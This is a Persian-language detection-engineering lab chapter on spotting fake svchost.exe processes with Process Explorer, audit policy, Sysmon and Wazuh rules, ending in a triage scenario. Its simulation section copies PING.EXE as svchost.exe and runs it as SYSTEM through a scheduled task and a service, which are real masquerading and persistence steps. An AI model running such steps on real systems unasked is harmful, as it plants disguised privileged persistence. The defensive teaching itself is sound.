اگر WS01 به اینترنت دسترسی ندارد، فایل را روی host خودتان دانلود و به ماشین منتقل کنید.

```powershell
# WS01, elevated PowerShell
C:\Tools\ProcessExplorer\procexp64.exe /accepteula
```

تنظیماتی که حتماً انجام دهید:

- ‏**Options > Verify Image Signatures** : ستون Verified Signer اضافه می‌شود.
- ‏**View > Select Columns > Process Image** : ستون‌های Image Path، Command Line، User Name و Integrity Level را فعال کنید.
- ‏**View > Show Process Tree** : نمایش درختی (Ctrl+T).

حالا این‌ها را چک کنید:

- ‏csrss.exe، wininit.exe و winlogon.exe در ریشهٔ درخت هستند و پدر زنده ندارند.
- ‏services.exe و lsass.exe فرزند wininit.exe هستند.
- همهٔ svchost.exeها فرزند services.exe هستند.
- ‏explorer.exe در ریشه است، چون userinit.exe بسته شده.
- روی یک svchost دو بار کلیک کنید.
  تب Services نشان می‌دهد چه serviceهایی داخل آن هستند.

**ابزار 2 : PowerShell و CIM**

این روش روی هر سیستمی بدون نصب ابزار کار می‌کند و خروجی‌اش قابل ذخیره در گزارش است.

```powershell
# WS01, elevated PowerShell (without elevation ExecutablePath and CommandLine of SYSTEM processes are empty)
$procs = Get-CimInstance Win32_Process
$byId  = @{}
foreach ($p in $procs) { $byId[[int]$p.ProcessId] = $p }

$procs | Where-Object Name -eq 'svchost.exe' | ForEach-Object {
    $parent = $byId[[int]$_.ParentProcessId]
    # guard against PID reuse: a real parent must be older than the child
    if ($parent -and $parent.CreationDate -gt $_.CreationDate) { $parent = $null }
    $owner = Invoke-CimMethod -InputObject $_ -MethodName GetOwner
    [pscustomobject]@{
        PID     = $_.ProcessId
        PPID    = $_.ParentProcessId
        Parent  = $(if ($parent) { $parent.ExecutablePath } else { '<exited or reused>' })
        Path    = $_.ExecutablePath
        User    = "$($owner.Domain)\$($owner.User)"
        Cmd     = $_.CommandLine
    }
} | Sort-Object PID | Format-Table -AutoSize -Wrap
```

پارامترهای مهم:

- ‏**Win32_Process.ParentProcessId** : همان PPID لحظهٔ ساخت.
  ویندوز آن را به‌روز نمی‌کند.
- ‏**CreationDate** : برای رد کردن PID reuse.
  اگر «پدر» از فرزند جوان‌تر است، پدر واقعی نیست.
- ‏**GetOwner** : user صاحب token.
  برای پروسس‌های protected ممکن است خالی برگردد.

خروجی نمونه (کوتاه‌شده) روی WS01:

```text
PID  PPID Parent                              Path                                User                        Cmd
---  ---- ------                              ----                                ----                        ---
1012  760 C:\Windows\system32\services.exe    C:\Windows\system32\svchost.exe     NT AUTHORITY\SYSTEM         C:\Windows\system32\svchost.exe -k DcomLaunch -p
1188  760 C:\Windows\system32\services.exe    C:\Windows\system32\svchost.exe     NT AUTHORITY\NETWORK SERVICE C:\Windows\system32\svchost.exe -k RPCSS -p
1312  760 C:\Windows\system32\services.exe    C:\Windows\system32\svchost.exe     NT AUTHORITY\SYSTEM         C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
2264  760 C:\Windows\system32\services.exe    C:\Windows\system32\svchost.exe     NT AUTHORITY\LOCAL SERVICE  C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog
5208  760 C:\Windows\system32\services.exe    C:\Windows\system32\svchost.exe     CORP\m.ahmadi               C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s CDPUserSvc
```

چه چیزی طبیعی است:

- همهٔ PPIDها 760 است و 760 همان services.exe است.
- ‏userها SYSTEM، NETWORK SERVICE و LOCAL SERVICE هستند.
- خط آخر با user عادی اجرا شده، ولی -k UnistackSvcGroup و -s CDPUserSvc نشان می‌دهد یک per-user service است.

**ابزار 3 : tasklist برای نگاشت PID به service**

```cmd
:: WS01, cmd
tasklist /svc /fi "imagename eq svchost.exe"
```

خروجی برای هر PID فهرست serviceها را می‌دهد.
اگر یک svchost در این فهرست هیچ serviceی نداشته باشد (ستون Services برابر N/A)، باید دلیلش را پیدا کنید.

اسکریپت `scripts/BASE-01-Get-SvchostTriage.ps1` همین بررسی‌ها را به‌علاوهٔ signature، OriginalFilename و hash یک‌جا انجام می‌دهد.
در سناریوی بخش 4 از آن استفاده می‌کنیم.

### 3.3 مرحله 2 : روشن کردن advanced audit policy و command-line logging

روش درست در دامین GPO است.
اگر auditpol را روی خود ماشین بزنید و یک GPO هم advanced audit policy تعریف کرده باشد، تنظیم محلی شما در refresh بعدی GPO عوض می‌شود.

**الف) ساختن GPO روی DC01**

```powershell
# DC01, elevated PowerShell (GroupPolicy module)
New-GPO -Name 'BASE01-Audit-Baseline' -Comment 'BASE-01: process creation auditing and command line' |
    New-GPLink -Target 'OU=Workstations,DC=corp,DC=internal' -LinkEnabled Yes

# command line in 4688
Set-GPRegistryValue -Name 'BASE01-Audit-Baseline' `
    -Key 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' `
    -ValueName 'ProcessCreationIncludeCmdLine_Enabled' -Type DWord -Value 1

# PowerShell script block logging (4104), used from the next chapters onward
Set-GPRegistryValue -Name 'BASE01-Audit-Baseline' `
    -Key 'HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' `
    -ValueName 'EnableScriptBlockLogging' -Type DWord -Value 1

# Security log size: 512 MB (value is in KB)
Set-GPRegistryValue -Name 'BASE01-Audit-Baseline' `
    -Key 'HKLM\SOFTWARE\Policies\Microsoft\Windows\EventLog\Security' `
    -ValueName 'MaxSize' -Type DWord -Value 524288
```

اگر در lab شما WS01 در OU دیگری است، مقدار `-Target` را عوض کنید.
با `Get-ADComputer WS01 | Select-Object DistinguishedName` روی DC01 مسیر را ببینید.

‏advanced audit policy با Set-GPRegistryValue تنظیم نمی‌شود.
باید از GPMC استفاده کنید:

1. روی DC01 دستور `gpmc.msc` را اجرا کنید و GPO با نام BASE01-Audit-Baseline را Edit کنید.
2. به این مسیر بروید: `Computer Configuration > Policies > Windows Settings > Security Settings > Local Policies > Security Options`.
3. گزینهٔ `Audit: Force audit policy subcategory settings (Windows Vista or later) to override audit policy category settings` را Enabled کنید.
4. به این مسیر بروید: `Computer Configuration > Policies > Windows Settings > Security Settings > Advanced Audit Policy Configuration > Audit Policies`.
5. ‏subcategoryهای جدول بخش 2.12 را تنظیم کنید.
   مهم‌ترین : `Detailed Tracking > Audit Process Creation` روی Success.

‏GPMC تنظیمات advanced audit را در فایل `audit.csv` داخل SYSVOL ذخیره می‌کند:

```text
\\corp.internal\SYSVOL\corp.internal\Policies\{GPO-GUID}\Machine\Microsoft\Windows NT\Audit\audit.csv
```

**ب) اعمال و تأیید روی WS01**

```cmd
:: WS01, elevated cmd
gpupdate /force
gpresult /r /scope computer
auditpol /get /subcategory:{0CCE922B-69AE-11D9-BED3-505054503030}
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v SCENoApplyLegacyAuditPolicy
```

چه چیزی باید ببینید:

- ‏**gpresult** : در بخش Applied Group Policy Objects نام BASE01-Audit-Baseline آمده باشد.
- ‏**auditpol** : جلوی Process Creation مقدار Success آمده باشد.
  ‏GUID را به این دلیل استفاده کردیم که نام subcategory در ویندوز غیرانگلیسی ترجمه می‌شود.
- ‏**reg query** : هر دو مقدار 0x1 باشند.

**ج) جایگزین برای ماشین تنها (خارج از دامین)**

اسکریپت `scripts/BASE-01-Set-AuditPolicy.ps1` همین تنظیمات را با auditpol و registry روی یک ماشین انجام می‌دهد، قبلش از policy فعلی backup می‌گیرد و در پایان نتیجه را چاپ می‌کند.

```powershell
# WS01 (or any standalone test host), elevated PowerShell
Set-ExecutionPolicy -Scope Process Bypass -Force
.\BASE-01-Set-AuditPolicy.ps1 -WhatIf      # show what would change
.\BASE-01-Set-AuditPolicy.ps1              # apply, backup goes to C:\Windows\Temp\BASE01-auditpol-backup-<date>.csv
.\BASE-01-Set-AuditPolicy.ps1 -VerifyOnly  # only print the current state
```

**د) تست سریع 4688**

```powershell
# WS01, elevated PowerShell
whoami.exe /priv | Out-Null
Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4688; StartTime = (Get-Date).AddMinutes(-2) } |
    Where-Object { $_.Message -match 'whoami\.exe' } |
    Select-Object -First 1 -ExpandProperty Message
```

اگر خط `Process Command Line:` خالی بود، policy مربوط به command line اعمال نشده.
اگر هیچ eventی نیامد، subcategory Process Creation روشن نیست.

### 3.4 مرحله 3 : نصب Sysmon با community config

**الف) دریافت فایل‌ها** (روی host که اینترنت دارد)

- ‏**Sysmon** : فایل Sysmon.zip از `https://download.sysinternals.com/files/Sysmon.zip`.
- ‏**Config** : فایل `sysmonconfig.xml` از صفحهٔ Releases در `https://github.com/olafhartong/sysmon-modular/releases/latest`.
  این config برای Sysmon 15.21 ساخته شده.
  اگر نسخهٔ Sysmon شما فرق دارد، فایل نسخه‌دار مثل `sysmonconfig-14.16.xml` را بردارید.

هر دو را در `C:\Tools\Sysmon\` روی WS01 قرار دهید.

قبل از نصب، config را باز کنید و فقط این را چک کنید: تگ ریشه `<Sysmon schemaversion="...">` و بخش `HashAlgorithms`.
هیچ‌وقت configی را که نخوانده‌اید روی سیستم client نصب نکنید.

**ب) نصب**

```powershell
# WS01, elevated PowerShell
cd C:\Tools\Sysmon
Get-AuthenticodeSignature .\Sysmon64.exe | Format-List Status, SignerCertificate
.\Sysmon64.exe -accepteula -i .\sysmonconfig.xml
```

سوییچ‌ها:

- ‏**-accepteula** : پذیرش EULA بدون پنجره.
- ‏**-i <config>** : نصب service و driver با config.
- ‏**-c <config>** : به‌روزرسانی config روی Sysmon نصب‌شده.
  بدون فایل، config فعلی را چاپ می‌کند.
- ‏**-s** : چاپ schema نسخهٔ نصب‌شده.
- ‏**-u** : حذف Sysmon.

اسکریپت `scripts/BASE-01-Install-Sysmon.ps1` همین کار را با چک‌های بیشتر انجام می‌دهد: signature فایل، تشخیص نصب قبلی (و انتخاب -i یا -c)، هشدار اگر Sysmon داخلی ویندوز فعال است، و تأیید نهایی.

```powershell
# WS01, elevated PowerShell
.\BASE-01-Install-Sysmon.ps1 -SysmonDir C:\Tools\Sysmon -ConfigPath C:\Tools\Sysmon\sysmonconfig.xml
```

**ج) تأیید**

```powershell
# WS01, elevated PowerShell
Get-Service Sysmon64, SysmonDrv | Format-Table Name, Status, StartType
fltmc filters | Select-String -Pattern 'SysmonDrv'
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -MaxEvents 5 |
    Format-Table TimeCreated, Id, @{n='Summary';e={($_.Message -split "`n")[0]}} -AutoSize
```

چه چیزی باید ببینید:

- ‏**Sysmon64 و SysmonDrv** : هر دو Running.
- ‏**fltmc** : خط SysmonDrv با altitude برابر 385201.
- ‏**eventها** : event 4 (Sysmon service state changed) و event 16 (Sysmon config state changed) در لحظهٔ نصب، و بعد از آن event 1، 3، 11 و غیره.

### 3.5 مرحله 4 : رساندن eventها به Wazuh

‏agent ویندوز Wazuh به‌طور پیش‌فرض فقط Application، Security و System را می‌خواند.
‏channel مربوط به Sysmon پیش‌فرض نیست.

یک نکتهٔ مهم دیگر در ossec.conf پیش‌فرض agent ویندوز (نسخهٔ 4.14.x که من فایلش را خواندم) :
برای channel Security یک query تعریف شده که این eventها را دور می‌ریزد:

```xml
<query>Event/System[EventID != 5145 and EventID != 5156 and EventID != 5447 and
  EventID != 4656 and EventID != 4658 and EventID != 4663 and EventID != 4660 and
  EventID != 4670 and EventID != 4690 and EventID != 4703 and EventID != 4907 and
  EventID != 5152 and EventID != 5157]</query>
```

یعنی اگر بعداً auditing فایل یا token adjustment (4703) را روشن کنید، آن eventها به Wazuh نمی‌رسند مگر این query را عوض کنید.
4688 در این فهرست نیست و می‌رسد.

**الف) config مرکزی روی Wazuh manager**

فایل `configs/BASE-01-wazuh-agent-windows-channels.xml` بلوک `<agent_config>` لازم را دارد: Sysmon، PowerShell/Operational، TaskScheduler/Operational و WMI-Activity/Operational.
آن را داخل agent.conf گروه agentهای ویندوزی قرار دهید.
اگر گروه جدایی ندارید، از گروه default استفاده کنید.

```bash
# Wazuh manager 10.10.10.50, root shell
vi /var/ossec/etc/shared/default/agent.conf      # paste the <agent_config> block inside <agent_config>…</agent_config> list
/var/ossec/bin/verify-agent-conf -f /var/ossec/etc/shared/default/agent.conf
```

‏agent ظرف چند دقیقه config جدید را می‌گیرد و خودش restart می‌شود.
برای سریع‌تر شدن، روی WS01 این را بزنید:

```powershell
# WS01, elevated PowerShell
Restart-Service -Name WazuhSvc
Select-String -Path 'C:\Program Files (x86)\ossec-agent\ossec.log' -Pattern 'Analyzing event log' | Select-Object -Last 6
```

باید خطی ببینید که `Microsoft-Windows-Sysmon/Operational` را نام می‌برد.

**ب) ruleهای این فصل**

فایل `rules/wazuh/BASE-01-wazuh-rules.xml` را با scp به manager کپی کنید.
توضیح ترتیب parentها (61618 و 61619) در کامنت بالای همان فایل آمده.

```bash
# Wazuh manager 10.10.10.50, root shell
cp BASE-01-wazuh-rules.xml /var/ossec/etc/rules/BASE-01-wazuh-rules.xml
chown wazuh:wazuh /var/ossec/etc/rules/BASE-01-wazuh-rules.xml
chmod 660 /var/ossec/etc/rules/BASE-01-wazuh-rules.xml
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

‏`wazuh-analysisd -t` فقط syntax و بارگذاری ruleها را تست می‌کند.
اگر خطا داد، manager را restart نکنید.

تست rule با wazuh-logtest برای eventهای ویندوز ساده نیست.
‏decoder مربوط به eventchannel داخل کد Wazuh است و تیم Wazuh در گروه پشتیبانی خودش گفته که logtest نمی‌تواند event ویندوزی را مستقیم ارزیابی کند (موضوع issue شمارهٔ 2765 در GitHub مربوط به Wazuh؛ یک workaround در issue شمارهٔ 7651 آمده).
من این محدودیت را روی 4.14.11 تست نکرده‌ام.
پس ruleها را با شبیه‌سازی واقعی بخش 3.6 تست می‌کنیم، که چند ثانیه طول می‌کشد، و alertها را مستقیم روی manager می‌خوانیم:

```bash
# Wazuh manager 10.10.10.50, root shell; leave it running, then run the simulation on WS01
tail -f /var/ossec/logs/alerts/alerts.json | grep --line-buffered -E '"id":"(1001(1[0-5]|2[01])|61618)"'
```

هر خط یک alert به شکل JSON است.
فیلد `rule.id` و `rule.level` و `data.win.eventdata.image` را ببینید.
برای تست منفی، یک svchost سالم بسازید: روی WS01 دستور `Restart-Service -Name W32Time` را در PowerShell elevated بزنید.
روی سیستمی که serviceها جدا اجرا می‌شوند، این کار یک svchost.exe جدید با `-k LocalService -s W32Time` می‌سازد.
در خروجی بالا نباید هیچ alertی از 100110 تا 100121 ببینید.

‏ruleهای 100100 و 100101 در این فایل «lab only» هستند.
آن‌ها هر Sysmon event 1 و هر 4688 را با level 3 به alert تبدیل می‌کنند تا در Discover ببینید.
در محیط client این دو را حذف کنید.
حجمشان زیاد است.

### 3.6 مرحله 5 : شبیه‌سازی svchost جعلی

این شبیه‌سازی فقط روی WS01 داخل lab ایزوله اجرا می‌شود.
هیچ بدافزاری استفاده نمی‌کنیم.
فقط PING.EXE خود ویندوز را با نام svchost.exe کپی می‌کنیم (T1036.005 Match Legitimate Resource Name or Location و T1036.003 Rename Legitimate Utilities).
این همان چیزی است که Atomic Red Team هم برای masquerading تست می‌کند.
‏Atomic Red Team در یکی از فصل‌های بعدی نصب می‌شود (ID آن فصل هنوز در repo ثبت نشده).
اینجا با دستورهای خود ویندوز کار می‌کنیم.

سه نسخه می‌سازیم، از ساده به فریبنده:

| نسخه | چه کسی اجرا می‌کند | مسیر جعلی | parent | user |
|---|---|---|---|---|
| A | ‏user عادی از cmd.exe | C:\Users\Public\svchost.exe | cmd.exe | CORP\m.ahmadi |
| B | scheduled task | C:\ProgramData\Microsoft\svchost.exe | ‏svchost.exe (سرویس Schedule) | SYSTEM |
| C | service | C:\ProgramData\Microsoft\svchost.exe | services.exe | SYSTEM |

**نسخه A** : با CORP\m.ahmadi لاگین کنید و یک cmd.exe معمولی باز کنید.

```cmd
:: WS01, cmd as CORP\m.ahmadi (not elevated)
copy C:\Windows\System32\PING.EXE C:\Users\Public\svchost.exe
C:\Users\Public\svchost.exe -n 120 127.0.0.1
```

‏process حدود دو دقیقه زنده می‌ماند تا در Process Explorer ببینیدش.

**نسخه B و C** : با CORP\it.admin یک cmd.exe با Run as administrator باز کنید.

```cmd
:: WS01, elevated cmd as CORP\it.admin
copy C:\Windows\System32\PING.EXE C:\ProgramData\Microsoft\svchost.exe

:: variant B: scheduled task running as SYSTEM
schtasks /create /tn "BASE01\FakeSvchost" /tr "C:\ProgramData\Microsoft\svchost.exe -n 120 127.0.0.1" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn "BASE01\FakeSvchost"

:: variant C: service whose binary is the fake svchost
sc.exe create BASE01Svc binPath= "C:\ProgramData\Microsoft\svchost.exe -k netsvcs -p" start= demand DisplayName= "BASE01 Lab Service"
sc.exe start BASE01Svc
```

در `sc.exe` بعد از هر `=` یک space لازم است.
‏`sc.exe start` خطا برمی‌گرداند (معمولاً 1053 یا 1067).
این طبیعی است، چون PING.EXE یک service واقعی نیست و با SCM صحبت نمی‌کند.
ولی process ساخته شده و telemetry آن ثبت شده است، و همین را لازم داریم.

### 3.7 مرحله 6 : خواندن telemetry

همهٔ زمان‌ها در نمونه‌ها UTC هستند.
زمان تهران (+03:30) را جلوی هر کدام نوشته‌ام.
‏Sysmon فیلد UtcTime را همیشه UTC می‌نویسد.
‏Event Viewer زمان TimeCreated را به زمان محلی نشان می‌دهد ولی در XML آن را UTC ذخیره می‌کند.
در گزارش همیشه منطقهٔ زمانی را بنویسید.

‏**timeline شبیه‌سازی روی WS01**

| UTC | تهران | رویداد | منبع |
|---|---|---|---|
| 2026-12-08 07:12:04 | 10:42:04 | نسخه A : C:\Users\Public\svchost.exe با PID 8124 از cmd.exe با PID 7316 | ‏Sysmon 1، Security 4688 |
| 2026-12-08 07:20:09 | 10:50:09 | ساخت task با نام \BASE01\FakeSvchost | ‏Security 4698، TaskScheduler 106 |
| 2026-12-08 07:20:11 | 10:50:11 | نسخه B : C:\ProgramData\Microsoft\svchost.exe با PID 5544 از svchost.exe با PID 1312 | ‏Sysmon 1، Security 4688 |
| 2026-12-08 07:31:47 | 11:01:47 | نصب service با نام BASE01Svc | ‏System 7045، Security 4697 |
| 2026-12-08 07:32:02 | 11:02:02 | نسخه C : C:\ProgramData\Microsoft\svchost.exe با PID 6700 از services.exe با PID 760 | ‏Sysmon 1، Security 4688 |

‏PIDها در این lab : services.exe برابر 760 (0x2F8)، svchost سرویس Schedule برابر 1312 (0x520)، explorer.exe برابر 4920 (0x1338)، cmd.exe برابر 7316 (0x1C94).

**نسخه C در Sysmon event 1**

```text
Log Name:      Microsoft-Windows-Sysmon/Operational
Event ID:      1
Computer:      WS01.corp.internal

Process Create:
RuleName: -
UtcTime: 2026-12-08 07:32:02.417
ProcessGuid: {7c2e4a91-1a52-6755-9c01-000000001100}
ProcessId: 6700
Image: C:\ProgramData\Microsoft\svchost.exe
FileVersion: 10.0.26100.1 (WinBuild.160101.0800)
Description: TCP/IP Ping Command
Product: Microsoft® Windows® Operating System
Company: Microsoft Corporation
OriginalFileName: ping.exe
CommandLine: C:\ProgramData\Microsoft\svchost.exe -k netsvcs -p
CurrentDirectory: C:\Windows\system32\
User: NT AUTHORITY\SYSTEM
LogonGuid: {7c2e4a91-0f10-6755-e703-000000000000}
LogonId: 0x3E7
TerminalSessionId: 0
IntegrityLevel: System
Hashes: SHA256=<SHA256 of C:\Windows\System32\PING.EXE on WS01>,IMPHASH=<IMPHASH of PING.EXE>
ParentProcessGuid: {7c2e4a91-0f11-6755-0b00-000000001100}
ParentProcessId: 760
ParentImage: C:\Windows\System32\services.exe
ParentCommandLine: C:\Windows\system32\services.exe
ParentUser: NT AUTHORITY\SYSTEM
```

‏hashها را عمداً placeholder گذاشته‌ام.
روی WS01 خودتان با `Get-FileHash C:\Windows\System32\PING.EXE -Algorithm SHA256` مقدار واقعی را ببینید و با event مقایسه کنید.
‏GUIDها هم نمونه‌اند.
مقدار OriginalFileName را روی build خودتان با این دستور ببینید: `(Get-Item C:\Windows\System32\PING.EXE).VersionInfo.OriginalFilename`.
بعضی ابزارها برای فایل‌های سیستمی نام فایل MUI را برمی‌گردانند (مثل ping.exe.mui).
مطمئن نیستم Sysmon روی همهٔ buildها کدام را نشان می‌دهد.
برای detection مهم نیست، چون در هر دو حالت svchost.exe نیست.

**همان لحظه در Security event 4688**

```text
Log Name:      Security
Event ID:      4688
Task Category: Process Creation
Keywords:      Audit Success
Computer:      WS01.corp.internal

A new process has been created.

Creator Subject:
	Security ID:		SYSTEM
	Account Name:		WS01$
	Account Domain:		CORP
	Logon ID:		0x3E7

Target Subject:
	Security ID:		NULL SID
	Account Name:		-
	Account Domain:		-
	Logon ID:		0x0

Process Information:
	New Process ID:		0x1a2c
	New Process Name:	C:\ProgramData\Microsoft\svchost.exe
	Token Elevation Type:	TokenElevationTypeDefault (1)
	Mandatory Label:		Mandatory Label\System Mandatory Level
	Creator Process ID:	0x2f8
	Creator Process Name:	C:\Windows\System32\services.exe
	Process Command Line:	C:\ProgramData\Microsoft\svchost.exe -k netsvcs -p
```

‏0x1a2c همان 6700 است و 0x2f8 همان 760.
در XML همین event، Token Elevation Type به‌صورت `%%1936` و Mandatory Label به‌صورت `S-1-16-16384` ذخیره شده.

**مقایسهٔ فیلد به فیلد**

| موضوع | ‏Security 4688 (نام فیلد در XML) | Sysmon 1 | نکته |
|---|---|---|---|
| فایل اجرایی جدید | NewProcessName | Image | مسیر از kernel می‌آید و قابل اعتمادتر از command line است |
| ‏PID جدید | NewProcessId (hex) | ProcessId (decimal) | قبل از join کردن تبدیل کنید |
| ‏PID پدر | ProcessId (hex) | ParentProcessId | تله: در 4688 فیلد ProcessId یعنی پدر، نه خود process |
| مسیر پدر | ParentProcessName | ParentImage | از Windows 10 و Server 2016 به بعد در 4688 هست |
| command line | CommandLine | CommandLine | در 4688 فقط با policy جداگانه. توسط سازنده تعیین می‌شود |
| ‏command line پدر | وجود ندارد | ParentCommandLine | – |
| حساب | ‏SubjectUserName و SubjectDomainName (حساب سازنده) | ‏User (حساب process جدید) | در 4688 برای SYSTEM نام ماشین با $ می‌آید، مثل WS01$ |
| حساب هدف | TargetUserName | وجود ندارد | وقتی process با حساب دیگری ساخته شود (مثلاً runas) پر می‌شود. در غیر این صورت معمولاً `-` و NULL SID است |
| logon session | SubjectLogonId | LogonId | برای اتصال به 4624 |
| integrity | MandatoryLabel (SID) | ‏IntegrityLevel (متن) | – |
| elevation | TokenElevationType | وجود ندارد | فقط در 4688 |
| hash | وجود ندارد | Hashes | – |
| نام اصلی فایل | وجود ندارد | OriginalFileName | قوی‌ترین فیلد برای rename |
| شناسهٔ یکتا | وجود ندارد | ‏ProcessGuid و ParentProcessGuid | حل مشکل PID reuse |
| پیش‌نیاز | ‏subcategory Process Creation و policy command line | نصب Sysmon و config | – |
| ردّ دستکاری | ‏1102 (Security log cleared)، 4719 (تغییر audit policy) | ‏event 4 (توقف service)، 16 (تغییر config)، و نبودن ناگهانی eventها | – |

**نسخه A و B به‌طور خلاصه**

| فیلد | نسخه A | نسخه B |
|---|---|---|
| UtcTime | 2026-12-08 07:12:04.318 | 2026-12-08 07:20:11.902 |
| Image | C:\Users\Public\svchost.exe | C:\ProgramData\Microsoft\svchost.exe |
| ProcessId | 8124 (0x1FBC) | 5544 (0x15A8) |
| CommandLine | C:\Users\Public\svchost.exe -n 120 127.0.0.1 | C:\ProgramData\Microsoft\svchost.exe -n 120 127.0.0.1 |
| ParentImage | C:\Windows\System32\cmd.exe | C:\Windows\System32\svchost.exe |
| ParentCommandLine | "C:\Windows\system32\cmd.exe" | C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule |
| ParentProcessId | 7316 | 1312 |
| User | CORP\m.ahmadi | NT AUTHORITY\SYSTEM |
| IntegrityLevel | Medium | System |
| LogonId | 0x4A3F21 | 0x3E7 |
| 4688 TokenElevationType | ‏%%1936 (user عادی، بدون split token) | %%1936 |
| 4688 Subject | CORP\m.ahmadi | CORP\WS01$ |

### 3.8 مرحله 7 : پیدا کردن با query

**روی خود WS01 با PowerShell**

‏XPath در Event Log از contains() و ends-with() پشتیبانی نمی‌کند.
پس فقط با مقدار دقیق فیلتر می‌کنیم و بقیه را در PowerShell انجام می‌دهیم.

```powershell
# WS01, elevated PowerShell: every Sysmon process create whose Image is named svchost.exe but is not the real one
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath '*[System[EventID=1]]' -MaxEvents 5000 |
    ForEach-Object {
        $d = @{}
        foreach ($n in ([xml]$_.ToXml()).Event.EventData.Data) { $d[$n.Name] = $n.'#text' }
        [pscustomobject]@{ UtcTime=$d.UtcTime; PID=$d.ProcessId; Image=$d.Image; Parent=$d.ParentImage; User=$d.User; Orig=$d.OriginalFileName; Cmd=$d.CommandLine }
    } |
    Where-Object { $_.Image -like '*\svchost.exe' -and $_.Image -notin @('C:\Windows\System32\svchost.exe','C:\Windows\SysWOW64\svchost.exe') } |
    Format-Table -AutoSize -Wrap
```

‏`-notin` در PowerShell به حروف بزرگ و کوچک حساس نیست، پس `C:\Windows\system32\svchost.exe` هم مجاز شمرده می‌شود.

برای دیدن 4688 و Sysmon 1 کنار هم، اسکریپت `scripts/BASE-01-Get-ProcessCreation.ps1` هر دو را می‌خواند، PIDهای hex را به decimal تبدیل می‌کند و یک خروجی یکسان می‌دهد:

```powershell
# WS01, elevated PowerShell
.\BASE-01-Get-ProcessCreation.ps1 -ImageName svchost.exe -StartTime '2026-12-08 10:40' -EndTime '2026-12-08 11:05' |
    Sort-Object TimeUtc, Source | Format-Table TimeUtc, Source, PID, PPID, Image, ParentImage, User, CommandLine -AutoSize -Wrap
```

‏`-StartTime` و `-EndTime` به زمان محلی ماشین (تهران) هستند.
خروجی برای هر process دو خط دارد: یکی از Security و یکی از Sysmon.
اگر فقط یکی آمد، یکی از منابع کار نمی‌کند و این خودش یک یافته است.

**در Wazuh dashboard**

مسیر : Wazuh dashboard > Explore > Discover (در بعضی نسخه‌ها Threat Hunting > Events)، index pattern برابر `wazuh-alerts-*`، بازه برابر روز 2026-12-08.

```text
rule.id:(100110 or 100111 or 100112 or 100113 or 100115 or 100120 or 100121)
```

```text
data.win.system.eventID:1 and data.win.eventdata.image:*svchost.exe and not data.win.eventdata.image:"C:\Windows\System32\svchost.exe"
```

```text
rule.id:61618
```

نکته‌ها:

- ‏query دوم فقط وقتی جواب دارد که eventها alert شده باشند.
  ‏ruleهای پایه برای Sysmon event 1 level صفر دارند و level صفر در wazuh-alerts ذخیره نمی‌شود.
  برای همین ruleهای lab-only با شماره 100100 و 100101 را گذاشتیم.
- مقدار فیلدها keyword است و مقایسهٔ آن به حروف بزرگ و کوچک حساس است.
  ‏`C:\Windows\System32` و `C:\Windows\system32` دو مقدار متفاوت‌اند.
- ‏rule 61618 در ruleset پیش‌فرض Wazuh (فایل 0595-win-sysmon_rules.xml) هر Sysmon event 1 با image شامل svchost.exe را level 12 می‌دهد.
  ‏rule فرزندش 61619 اگر parentImage شامل `\services.exe` باشد، level را صفر می‌کند.
  پس نسخه C در ruleset پیش‌فرض هیچ alertی نمی‌دهد.
  ‏rule 61619 خودش level صفر دارد و هیچ‌وقت در wazuh-alerts دیده نمی‌شود.
  برای همین در query سوم فقط 61618 آمده.
  وقتی ruleهای این فصل نصب شوند، alert نهایی برای svchost جعلی 100110 است، نه 61618، چون Wazuh عمیق‌ترین rule فرزند را گزارش می‌کند.
  این را در بخش 6 باز می‌کنیم.

**با Sigma**

فایل `rules/sigma/BASE-01-sigma-rules.yml` همین منطق را به‌صورت Sigma دارد.
برای تبدیل به query یک SIEM دیگر از sigma-cli استفاده کنید.
تبدیل برای Wazuh را در فصل‌های detection engineering کار می‌کنیم.

### 3.9 پاک‌سازی

```cmd
:: WS01, elevated cmd
sc.exe delete BASE01Svc
schtasks /delete /tn "BASE01\FakeSvchost" /f
del /f C:\Users\Public\svchost.exe C:\ProgramData\Microsoft\svchost.exe
```

‏Sysmon و audit policy را نگه دارید.
فصل‌های بعد به آن‌ها نیاز دارند.

## 4. سناریوی عملی : svchost واقعی یا جعلی؟

### 4.1 صورت مسئله

‏client شما یک ticket باز کرده:
«آنتی‌ویروس روی WS02 چیزی پیدا نکرده، ولی کاربر می‌گوید سیستم کند شده و چند svchost.exe عجیب در Task Manager دیده.»
همکار Tier 1 با اسکریپت triage این خروجی را از WS02 گرفته و برای شما فرستاده.
زمان گرفتن خروجی : 2026-12-09 06:15 UTC (09:45 تهران).
روی WS02، services.exe با PID 748 در حال اجراست و user وارد شده CORP\r.karimi است.

```text
PID   PPID  ParentPath                                   Path                                  User                          CommandLine
----  ----  ------------------------------------------   -----------------------------------   ---------------------------   -----------------------------------------------------------
 996   748  C:\Windows\System32\services.exe             C:\Windows\System32\svchost.exe       NT AUTHORITY\SYSTEM           C:\Windows\system32\svchost.exe -k DcomLaunch -p
1304   748  C:\Windows\System32\services.exe             C:\Windows\System32\svchost.exe       NT AUTHORITY\SYSTEM           C:\Windows\system32\svchost.exe -k netsvcs -p -s Schedule
2240   748  C:\Windows\System32\services.exe             C:\Windows\System32\svchost.exe       NT AUTHORITY\LOCAL SERVICE    C:\Windows\system32\svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog
5172   748  C:\Windows\System32\services.exe             C:\Windows\System32\svchost.exe       CORP\r.karimi                 C:\Windows\system32\svchost.exe -k UnistackSvcGroup -s CDPUserSvc
6044   748  C:\Windows\System32\services.exe             C:\ProgramData\Microsoft\svchost.exe  NT AUTHORITY\SYSTEM           C:\ProgramData\Microsoft\svchost.exe -k netsvcs -p
